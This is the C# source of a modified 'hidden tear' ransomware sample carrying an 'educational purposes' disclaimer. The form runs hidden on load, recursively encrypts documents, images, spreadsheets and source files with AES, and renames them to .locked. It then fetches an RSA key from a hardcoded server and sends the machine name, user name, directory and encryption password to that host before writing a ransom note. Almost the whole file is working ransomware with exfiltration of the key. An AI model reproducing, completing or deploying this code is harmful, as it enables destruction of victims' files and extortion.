/*
 _     _     _     _              _                  
| |   (_)   | |   | |            | |                 
| |__  _  __| | __| | ___ _ __   | |_ ___  __ _ _ __ 
| '_ \| |/ _` |/ _` |/ _ \ '_ \  | __/ _ \/ _` | '__|
| | | | | (_| | (_| |  __/ | | | | ||  __/ (_| | |   
|_| |_|_|\__,_|\__,_|\___|_| |_|  \__\___|\__,_|_|  
 
 * Coded by Utku Sen(Jani) / August 2015 Istanbul / utkusen.com 
 * hidden tear may be used only for Educational Purposes. Do not use it as a ransomware!
 * You could go to jail on obstruction of justice charges just for running hidden tear, even though you are innocent.
 * 
 * Ve durdu saatler 
 * Susuyor seni zaman
 * Sesin dondu kulagimda
 * Dedi uykudan uyan
 * 
 * Yine boyle bir aksamdi
 * Sen guluyordun ya gozlerimin icine
 * Feslegenler boy vermisti
 * Gokten parlak bir yildiz dustu pesine
 * Sakladim gozyaslarimi
 */

using System;
using System.Diagnostics;
using System.Collections.Generic;
using System.ComponentModel;
using System.Data;
using System.Drawing;
using System.Linq;
using System.Text;
using Newtonsoft.Json;
using System.Threading.Tasks;
using System.Windows.Forms;
using System.Security;
using System.Security.Cryptography;
using System.IO;
using System.Net;
using Microsoft.Win32;
using System.Runtime.InteropServices;
using System.Text.RegularExpressions;
using System.Net.Sockets;
using System.Web;

namespace hidden_tear
{
    public partial class Form1 : Form
    {
        string userName = Environment.UserName;
        string computerName = System.Environment.MachineName.ToString();
        string currentDir = AppDomain.CurrentDomain.BaseDirectory.ToString();

        string url = "http://10.81.89.100:5000";
        public Form1()
        {
            InitializeComponent();
        }

        private void Form1_Load(object sender, EventArgs e)
        {
            Opacity = 0;
            this.ShowInTaskbar = false;
            //starts encryption at form load
            startAction();

        }

        private void Form_Shown(object sender, EventArgs e)
        {
            Visible = false;
            Opacity = 100;
        }

        //AES encryption algorithm
        public byte[] AES_Encrypt(byte[] bytesToBeEncrypted, byte[] passwordBytes)
        {
            byte[] encryptedBytes = null;
            byte[] saltBytes = new byte[] { 1, 2, 3, 4, 5, 6, 7, 8 };
            using (MemoryStream ms = new MemoryStream())
            {
                using (RijndaelManaged AES = new RijndaelManaged())
                {
                    AES.KeySize = 256;
                    AES.BlockSize = 128;

                    var key = new Rfc2898DeriveBytes(passwordBytes, saltBytes, 1000);
                    AES.Key = key.GetBytes(AES.KeySize / 8);
                    AES.IV = key.GetBytes(AES.BlockSize / 8);

                    AES.Mode = CipherMode.CBC;

                    using (var cs = new CryptoStream(ms, AES.CreateEncryptor(), CryptoStreamMode.Write))
                    {
                        cs.Write(bytesToBeEncrypted, 0, bytesToBeEncrypted.Length);
                        cs.Close();
                    }
                    encryptedBytes = ms.ToArray();
                }
            }

            return encryptedBytes;
        }

        //creates random password for encryption
        public string CreatePassword(int length)
        {
            const string valid = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890*!=&?&/";
            StringBuilder res = new StringBuilder();
            Random rnd = new Random();
            while (0 < length--){
                res.Append(valid[rnd.Next(valid.Length)]);
            }
            return res.ToString();
        }

        //Sends created password target location
        //public void SendPassword(string password) {

        //    string info = computerName + "-" + userName + " " + password;
        //    string path = Path.Combine(currentDir, "passwords.txt");
        //    //if (!File.Exists(path)) File.Create(path);
        //    File.AppendAllText(path, info + Environment.NewLine);
        //    //var fullUrl = targetURL + info;
        //    //var conent = new System.Net.WebClient().DownloadString(fullUrl);
        //}
        public RSAParameters ParsePemPublicKey(string pem)
        {
            // Loại bỏ header, footer và ký tự xuống dòng
            pem = pem.Replace("-----BEGIN PUBLIC KEY-----", "")
                     .Replace("-----END PUBLIC KEY-----", "")
                     .Replace("\n", "")
                     .Replace("\r", "");
            byte[] keyBytes = Convert.FromBase64String(pem);

            // Giả sử định dạng SubjectPublicKeyInfo
            // Bỏ qua 24 byte đầu (header của SubjectPublicKeyInfo)
            // Cụ thể: 30 82 01 0a 02 82 01 01 00 (9 bytes) + modulus (256 bytes for 2048-bit key) + exponent
            byte[] modulus = new byte[384]; // 3072-bit = 384 bytes
            byte[] exponent = new byte[3];  // Thường là 65537 (3 bytes: 01 00 01)
            Buffer.BlockCopy(keyBytes, 29, modulus, 0, 384); // Bắt đầu từ byte 29 để lấy modulus
            Buffer.BlockCopy(keyBytes, 413, exponent, 0, 3); // Lấy exponent sau modulus

            return new RSAParameters
            {
                Modulus = modulus,
                Exponent = exponent
            };
        }

        public RSACryptoServiceProvider GetKey() {
            string tmp_url = url + "/getk";
            using (var wc = new WebClient())
            {
                wc.Headers[HttpRequestHeader.ContentType] = "application/json";
                string jsonResp = wc.UploadString(tmp_url, "{}");
                var pubObj = JsonConvert.DeserializeObject<dynamic>(jsonResp);
                string pubPem = pubObj.k;
                MessageBox.Show(pubPem, "Tiêu đề", MessageBoxButtons.OK, MessageBoxIcon.Information);

                RSACryptoServiceProvider rsa = new RSACryptoServiceProvider(3072);
                rsa.ImportParameters(ParsePemPublicKey(pubPem));
                return rsa;
            }
        }

        public void SendPassword(string password, RSACryptoServiceProvider rsa)
        {

            string tmp_url = url + "/send?data=";
            string info = computerName + "-" + userName + "-" + currentDir + "-" + password;
            //string path = Path.Combine(currentDir, "passwords.txt");
            MessageBox.Show(info, "Tiêu đề", MessageBoxButtons.OK, MessageBoxIcon.Information);

            byte[] dataBytes = Encoding.UTF8.GetBytes(info);

            byte[] encryptedData = rsa.Encrypt(dataBytes, true);
            string sent_info = BitConverter.ToString(encryptedData).Replace("-", "");

            tmp_url += Uri.EscapeDataString(sent_info);
            MessageBox.Show(tmp_url, "Tiêu đề", MessageBoxButtons.OK, MessageBoxIcon.Information);

            var resp = new System.Net.WebClient().DownloadString(tmp_url);

            return;
    }

        //Encrypts single file
        public void EncryptFile(string file, string password)
        {

            byte[] bytesToBeEncrypted = File.ReadAllBytes(file);
            byte[] passwordBytes = Encoding.UTF8.GetBytes(password);

            // Hash the password with SHA256
            passwordBytes = SHA256.Create().ComputeHash(passwordBytes);

            byte[] bytesEncrypted = AES_Encrypt(bytesToBeEncrypted, passwordBytes);

            File.WriteAllBytes(file, bytesEncrypted);
            System.IO.File.Move(file, file+".locked");

        }

        //encrypts target directory
        public void encryptDirectory(string location, string password)
        {
            
            //extensions to be encrypt
            var validExtensions = new[]
            {
                ".txt", ".doc", ".docx", ".xls", ".xlsx", ".ppt", ".pptx", ".odt", ".jpg", ".png", ".csv", ".sql", ".mdb", ".sln", ".php", ".asp", ".aspx", ".html", ".xml", ".psd"
            };

            string[] files = Directory.GetFiles(location);
            string[] childDirectories = Directory.GetDirectories(location);
            for (int i = 0; i < files.Length; i++){
                string extension = Path.GetExtension(files[i]);
                if (validExtensions.Contains(extension))
                {
                    EncryptFile(files[i],password);
                }
            }
            for (int i = 0; i < childDirectories.Length; i++){
                encryptDirectory(childDirectories[i],password);
            }
            
            
        }

        public void startAction()
        {
            string password = CreatePassword(15);
            string path = currentDir;
            encryptDirectory(path,password);
            SendPassword(password, GetKey());
            messageCreator();
            password = null;
            System.Windows.Forms.Application.Exit();
        }

        public void messageCreator()
        {
            string path = Path.Combine(currentDir, "Encrypted_Message.txt");
            string[] lines = { "Open passwords.txt"};
            System.IO.File.WriteAllLines(path, lines);
        }
    }
}
